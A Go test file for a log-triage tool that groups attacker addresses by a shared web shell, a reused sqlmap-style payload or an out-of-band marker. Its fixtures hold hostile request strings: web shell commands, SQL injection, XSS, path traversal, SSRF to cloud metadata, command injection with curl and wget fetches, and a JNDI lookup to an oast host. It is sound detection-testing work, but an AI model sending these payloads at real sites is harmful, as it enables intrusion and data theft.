package triage

import (
	"fmt"
	"slices"
	"testing"
	"time"
)

type visitRow struct {
	ip     string
	at     time.Duration
	target string
	status int
	kinds  []string
}

// runVisits learns the baseline from every row, then feeds the rows by
// client and time as the sorter does, one visit per client.
func runVisits(rows []visitRow) Report {
	slices.SortStableFunc(rows, func(a, b visitRow) int {
		if a.ip != b.ip {
			if a.ip < b.ip {
				return -1
			}
			return 1
		}
		return int(a.at - b.at)
	})
	b := NewBaseline()
	reqs := make([]row, len(rows))
	for i, v := range rows {
		r := request(i)
		r.IP, r.Time, r.Status, r.Size, r.Agent = v.ip, base.Add(v.at), v.status, 1800, "curl/8.5.0"
		r.Path, r.Query, _ = cut(v.target)
		reqs[i] = r
		b.Observe(r)
	}
	a := New(b, Options{})
	for i := 0; i < len(reqs); {
		j := i
		for j < len(reqs) && reqs[j].IP == reqs[i].IP {
			j++
		}
		signals := make([]signal, j-i)
		for k := range signals {
			signals[k].Kinds = rows[i+k].kinds
		}
		for k := i; k < j; k++ {
			b.Classify(&reqs[k])
		}
		a.Add(reqs[i:j], signals)
		a.FinishVisit()
		i = j
	}
	return a.Report()
}

func cut(target string) (string, string, bool) {
	for i := 0; i < len(target); i++ {
		if target[i] == '?' {
			return target[:i], target[i+1:], true
		}
	}
	return target, "", false
}

func groupsOf(r Report, rule string) []Rotation {
	var out []Rotation
	for _, g := range r.Rotations {
		if g.Rule == rule {
			out = append(out, g)
		}
	}
	return out
}

// One web shell in an upload folder used from a second address a day later.
func TestSharedShellAcrossDays(t *testing.T) {
	const shell = "/wp-content/uploads/2026/11/cache.php"
	use := func(ip string, at time.Duration, status int) []visitRow {
		var rows []visitRow
		for i, cmd := range []string{"id", "whoami", "uname%20-a"} {
			rows = append(rows, visitRow{ip, at + time.Duration(i)*10*time.Second, shell + "?c=" + cmd, status, nil})
		}
		return rows
	}
	day := 24 * time.Hour
	g := groupsOf(runVisits(append(use("147.45.112.3", 0, 200), use("147.45.113.77", day+time.Minute, 200)...)), "SHARED-SHELL")
	if len(g) != 1 || !slices.Equal(g[0].Addresses, []string{"147.45.112.3", "147.45.113.77"}) || g[0].Severity != high {
		t.Fatalf("%+v", g)
	}
	// One address used the shell every day for two weeks, and a second
	// one joined on the last day.
	var daily []visitRow
	for d := 0; d < 15; d++ {
		daily = append(daily, use("147.45.112.3", time.Duration(d)*day, 200)...)
	}
	daily = append(daily, use("185.220.101.9", 14*day+6*time.Hour, 200)...)
	// The group holds the whole use, and counts each request in it.
	if g := groupsOf(runVisits(daily), "SHARED-SHELL"); len(g) != 1 || !g[0].First.Equal(base) ||
		!g[0].Last.Equal(base.Add(14*day+6*time.Hour+20*time.Second)) || g[0].Requests != 15*3+3 {
		t.Errorf("daily use: %+v", g)
	}
	// A year of daily use from three addresses, past the days one address
	// keeps apart, is still one group that counts every request. A second
	// address that came back only on the last day of a long use joins it.
	var year, late []visitRow
	for _, ip := range []string{"147.45.112.3", "147.45.113.77", "185.220.101.9"} {
		for d := 0; d < 400; d++ {
			year = append(year, use(ip, time.Duration(d)*day, 200)...)
		}
	}
	for d := 0; d < 200; d++ {
		late = append(late, use("147.45.112.3", time.Duration(d)*day, 200)...)
	}
	late = append(late, use("185.220.101.9", 199*day+time.Hour, 200)...)
	for name, want := range map[string]struct {
		rows     []visitRow
		requests int
		last     time.Duration
	}{
		"a year":        {year, 3 * 400 * 3, 399*day + 20*time.Second},
		"a late return": {late, 200*3 + 3, 199*day + time.Hour + 20*time.Second},
	} {
		if g := groupsOf(runVisits(want.rows), "SHARED-SHELL"); len(g) != 1 || g[0].Requests != want.requests ||
			!g[0].First.Equal(base) || !g[0].Last.Equal(base.Add(want.last)) {
			t.Errorf("%s: %+v", name, g)
		}
	}
	// Use that stops for more than a week starts another group.
	var apart []visitRow
	for _, d := range []time.Duration{0, 1, 10, 11} {
		ip := "147.45.112.3"
		if d%10 == 1 {
			ip = "185.220.101.9"
		}
		apart = append(apart, use(ip, d*day, 200)...)
	}
	if g := groupsOf(runVisits(apart), "SHARED-SHELL"); len(g) != 2 || g[0].Requests != 6 || g[1].Requests != 6 {
		t.Errorf("two periods: %+v", g)
	}
	popular := append(use("147.45.112.3", 0, 200), use("147.45.113.77", day, 200)...)
	for i := 0; i < rareClients; i++ {
		popular = append(popular, visitRow{fmt.Sprintf("192.0.2.%d", i+1), time.Duration(i) * time.Hour, shell, 200, nil})
	}
	for name, rows := range map[string][]visitRow{
		"a week and a day apart": append(use("147.45.112.3", 0, 200), use("147.45.113.77", 8*day, 200)...),
		"a popular script":       popular,
		"no response body":       append(use("147.45.112.3", 0, 404), use("147.45.113.77", day, 404)...),
		"outside an upload folder": {
			{"147.45.112.3", 0, "/index.php?c=id", 200, nil}, {"147.45.113.77", day, "/index.php?c=id", 200, nil},
		},
	} {
		if g := groupsOf(runVisits(rows), "SHARED-SHELL"); len(g) != 0 {
			t.Errorf("%s: %+v", name, g)
		}
	}
}

// Elsewhere than an upload folder, a script links addresses only when they
// sent commands and it answered nobody else.
func TestSharedShellOutsideUploads(t *testing.T) {
	day := 24 * time.Hour
	cmd := []string{"cmd-injection"}
	rows := []visitRow{{"147.45.112.3", 0, "/inc/x.php?cmd=whoami", 200, cmd}, {"147.45.113.77", day, "/inc/x.php?cmd=id", 200, cmd}}
	if g := groupsOf(runVisits(rows), "SHARED-SHELL"); len(g) != 1 {
		t.Errorf("commands: %+v", g)
	}
	visitor := visitRow{"192.0.2.7", 2 * time.Hour, "/contact.php", 200, nil}
	for name, rows := range map[string][]visitRow{
		// Two scanners attack a rarely used page of the site.
		"other attacks": {visitor,
			{"45.9.20.11", day, "/contact.php?name=%27%20OR%201%3D1--%20", 200, []string{"sqli"}},
			{"91.92.240.7", 2 * day, "/contact.php?name=%3Cscript%3Ealert(1)%3C/script%3E", 200, []string{"xss"}}},
		"other attacks on an unvisited page": {
			{"45.9.20.11", day, "/contact.php?name=%27%20OR%201%3D1--%20", 200, []string{"sqli"}},
			{"91.92.240.7", 2 * day, "/contact.php?name=%3Cscript%3Ealert(1)%3C/script%3E", 200, []string{"xss"}}},
		"an answer to another address": {visitor,
			{"45.9.20.11", day, "/contact.php?cmd=id", 200, cmd}, {"91.92.240.7", 2 * day, "/contact.php?cmd=whoami", 200, cmd}},
	} {
		if g := groupsOf(runVisits(rows), "SHARED-SHELL"); len(g) != 0 {
			t.Errorf("%s: %+v", name, g)
		}
	}
}

// A numbered shell is reported once, as a shell.
func TestSharedShellReplacesScript(t *testing.T) {
	rows := []visitRow{{"147.45.112.3", 0, "/uploads/shell2.php?cmd=id", 200, nil}, {"185.220.101.9", time.Hour, "/uploads/shell2.php?cmd=whoami", 200, nil}}
	r := runVisits(rows)
	if len(groupsOf(r, "SHARED-SHELL")) != 1 || len(groupsOf(r, "SHARED-SCRIPT")) != 0 {
		t.Fatalf("%+v", r.Rotations)
	}
	// A third address that got no body keeps the script group, which
	// says more.
	rows = append(rows, visitRow{"91.92.240.7", 2 * time.Hour, "/uploads/shell2.php?cmd=ls", 403, nil})
	if r := runVisits(rows); len(groupsOf(r, "SHARED-SHELL")) != 1 || len(groupsOf(r, "SHARED-SCRIPT")) != 1 {
		t.Fatalf("%+v", r.Rotations)
	}
}

func TestSharedSpecificAttack(t *testing.T) {
	// sqlmap marks its payloads with a token generated for each run.
	const payload = "/search?q=%27%20AND%200x71786a7a71%3D0x71786a7a71--%20"
	sqli := []string{"sqli"}
	two := []visitRow{{"198.51.100.4", 0, payload, 404, sqli}, {"203.0.113.9", 3 * 24 * time.Hour, payload, 200, sqli}}
	if g := groupsOf(runVisits(two), "SHARED-ATTACK"); len(g) != 1 || len(g[0].Addresses) != 2 || g[0].Severity != medium {
		t.Fatalf("%+v", g)
	}
	var campaign []visitRow
	for i := 0; i <= maxSharedAttack; i++ {
		campaign = append(campaign, visitRow{fmt.Sprintf("198.51.100.%d", i+1), time.Duration(i) * time.Hour, payload, 200, sqli})
	}
	xss := []string{"xss"}
	for name, rows := range map[string][]visitRow{
		"no success":    {{"198.51.100.4", 0, payload, 404, sqli}, {"203.0.113.9", time.Hour, payload, 403, sqli}},
		"a campaign":    campaign,
		"a short query": {{"198.51.100.4", 0, "/a?q=%27--", 200, sqli}, {"203.0.113.9", time.Hour, "/a?q=%27--", 200, sqli}},
		// Unrelated scanners send the same public payloads.
		"a public payload": {{"198.51.100.4", 0, "/products/357?file=../../../../etc/passwd", 200, []string{"path-traversal"}},
			{"203.0.113.9", 24 * time.Hour, "/products/357?file=../../../../etc/passwd", 200, []string{"path-traversal"}}},
		// The token is the site's, in a parameter the payload left alone.
		"a site token": {{"198.51.100.4", 0, "/item.php?v=a1b2c3d4e5f6a7b8&q=%3Cscript%3Ealert(1)%3C/script%3E", 200, xss},
			{"203.0.113.9", 24 * time.Hour, "/item.php?v=a1b2c3d4e5f6a7b8&q=%3Cscript%3Ealert(1)%3C/script%3E", 200, xss}},
	} {
		if g := groupsOf(runVisits(rows), "SHARED-ATTACK"); len(g) != 0 {
			t.Errorf("%s: %+v", name, g)
		}
	}
}

// An address that sprays commands at many scripts, or sends a new token in
// every request, keeps only its first ones, and the linking rules never
// take the keys of other rules.
func TestLinkBudget(t *testing.T) {
	c := collector{config: &Config{MaxCandidates: 1000, MaxNumeric: 1000, MaxKeys: 8}}
	r := request(0)
	r.IP = "198.51.100.4"
	for i := 0; i < maxLinksPerAddress+10; i++ {
		c.addDaily(&r, "SHARED-ATTACK", fmt.Sprint("payload", i), true)
	}
	if c.linkKeys != c.config.MaxKeys/4 || !c.limited {
		t.Fatalf("keys %d, limited %v", c.linkKeys, c.limited)
	}
	c.limited = false
	for i := 0; i < c.config.MaxKeys; i++ {
		if c.add(&r, "SHARED-INTENT", fmt.Sprint("task", i), 0, true) == nil {
			t.Fatalf("intent key %d refused", i)
		}
	}
	if c.add(&r, "SHARED-INTENT", "one more", 0, true) != nil || !c.limited {
		t.Fatal("no limit")
	}

	c = collector{config: DefaultConfig()}
	for _, kind := range []string{"SHARED-SHELL", "SHARED-ATTACK"} {
		for i := 0; i < maxLinksPerAddress+10; i++ {
			c.addDaily(&r, kind, fmt.Sprint("value", i), true)
		}
	}
	if c.linkKeys != 2*maxLinksPerAddress || c.linkCount != 2*maxLinksPerAddress || c.count != 0 || c.limited {
		t.Fatalf("keys %d, observations %d and %d, limited %v", c.linkKeys, c.linkCount, c.count, c.limited)
	}
	// Trimming a group gives its observations back to its own budget.
	c = collector{config: DefaultConfig()}
	for i := 0; i < 1100; i++ {
		r.IP = fmt.Sprintf("203.0.113.%d", i/400+1)
		c.add(&r, "SHARED-SHELL", "shell", 0, true)
	}
	if n := len(c.byKey[groupKey{id(r.Scope), id("shell"), "SHARED-SHELL"}].rows); c.linkCount != n || c.count != 0 {
		t.Fatalf("%d rows, observations %d and %d", n, c.linkCount, c.count)
	}
	c, r.IP = collector{config: DefaultConfig()}, "198.51.100.4"
	for _, kind := range []string{"SHARED-SHELL", "SHARED-ATTACK"} {
		for i := 0; i < maxLinksPerAddress+10; i++ {
			c.addDaily(&r, kind, fmt.Sprint("value", i), true)
		}
	}
	// A campaign gives its observations back.
	for i := 0; i <= maxSharedAttack; i++ {
		r.IP = fmt.Sprintf("203.0.113.%d", i+1)
		c.addDaily(&r, "SHARED-ATTACK", "value0", true)
	}
	if g := c.byKey[groupKey{id(r.Scope), id("value0"), "SHARED-ATTACK"}]; !g.campaign || len(g.rows) != 0 || c.linkCount != 2*maxLinksPerAddress-1 {
		t.Fatalf("%+v, observations %d", g, c.linkCount)
	}
}

// Each address keeps one observation a day, the first with context, and
// the group counts the others at their own times.
func TestAddDaily(t *testing.T) {
	var c collector
	r := request(0)
	r.IP = "198.51.100.4"
	for i, context := range []bool{false, false, true, false, false} {
		r.Time = base.Add(time.Duration(i) * time.Hour)
		c.addDaily(&r, "SHARED-ATTACK", "payload", context)
	}
	g := c.byKey[groupKey{id(r.Scope), id("payload"), "SHARED-ATTACK"}]
	if len(g.rows) != 1 || g.rows[0].record.Time != base.Add(2*time.Hour) || !g.rows[0].context || g.rows[0].merged.requests != 4 {
		t.Fatalf("%+v", g.rows)
	}
	r.Time = base.Add(30 * time.Hour)
	c.addDaily(&r, "SHARED-ATTACK", "payload", false)
	r.IP = "203.0.113.9"
	c.addDaily(&r, "SHARED-ATTACK", "payload", false)
	if len(g.rows) != 3 {
		t.Fatalf("%+v", g.rows)
	}
	// Twice, as for overlapping windows.
	for range 2 {
		m, ok := g.matchGroup("SHARED-ATTACK", g.rows, distribution{})
		if !ok || m.Requests != 7 || !m.First.Equal(base) || !m.Last.Equal(r.Time) || len(m.Evidence) != 2 || m.Evidence[0].Time != base.Add(2*time.Hour) {
			t.Fatalf("%+v", m)
		}
	}
}

func TestSpecificPayload(t *testing.T) {
	for target, want := range map[string]bool{
		"/x?cmd=wget%20http%3A%2F%2F45.61.137.9%2Fbins.sh":                                true,  // a download server
		"/x?u=${jndi:ldap://k3x9q2w7zz1m4p8r6t0v.oast.example/a}":                         true,  // an out-of-band host
		"/search?q=%27%20AND%200x71786a7a71%3D0x71786a7a71--%20":                          true,  // a per-run marker
		"/x?${jndi:ldap://k3x9q2w7zz1m4p8r6t0v.oast.example/a}":                           true,  // a query without a name
		"/fetch?url=k3x9q2w7zz1m4p8r6t0v.oast.example":                                    true,  // a bare host name
		"/products/357?file=../../../../etc/passwd":                                       false, // a public payload
		"/search?q=%27%20OR%201%3D1--%20":                                                 false,
		"/proxy?url=http://169.254.169.254/latest/meta-data/":                             false, // the cloud metadata address
		"/proxy?url=http://127.0.0.1:8080/admin":                                          false,
		"/ping?host=x%3Bping%20-c%201%208.8.8.8":                                          false, // a public resolver
		"/ping?host=x%3Bcurl%20http%3A%2F%2F198.51.100.7%2F":                              false, // a documentation address
		"/x?q=%3Cscript%3Ealert(document.domain)%3C/script%3E":                            false,
		"/s/5f2b9c7e1a3d4b6c8e0f1a2b3c4d5e6f?file=../../etc/passwd":                       false, // a token in the path is the page
		"/item?v=a1b2c3d4e5f6a7b8&q=%3Cscript%3Ealert(1)%3C/script%3E":                    false, // the site's token
		"/index.php?s=/x&function=call_user_func_array&vars%5B1%5D%5B%5D=HelloThinkPHP21": false, // a public token
		"/x?q=%27%20UNION%20SELECT%20Administrator2024--":                                 false, // a word and a number
	} {
		path, query, _ := cut(target)
		if got := specificPayload(path, query); got != want {
			t.Errorf("%s: %v, want %v", target, got, want)
		}
	}
}

func TestPayloadScans(t *testing.T) {
	for s, want := range map[string]bool{
		"wget http://45.61.137.9/x": true, "ip45.61.137.9:8080": true, "45.61.137.9": true,
		"1.2.3.4.5": false, "045.61.137.9": false, "10.0.0.1": false, "8.8.8.8": false,
		"../../etc": false, "v1.2.3": false, "2001:db8::1": false,
	} {
		if got := ownAddress(s); got != want {
			t.Errorf("address %q: %v", s, got)
		}
	}
	for s, want := range map[string]bool{
		"x 0x71786a7a71 y": true, "k3x9q2w7zz1m4p8r6t0v.oast": true, "a1b2c3d4e5f": false,
		"HelloThinkPHP21": false, "Administrator2024": false, "": false, "a1b2c3d4e5f6": true,
	} {
		if got := randomRun(s); got != want {
			t.Errorf("run %q: %v", s, got)
		}
	}
}
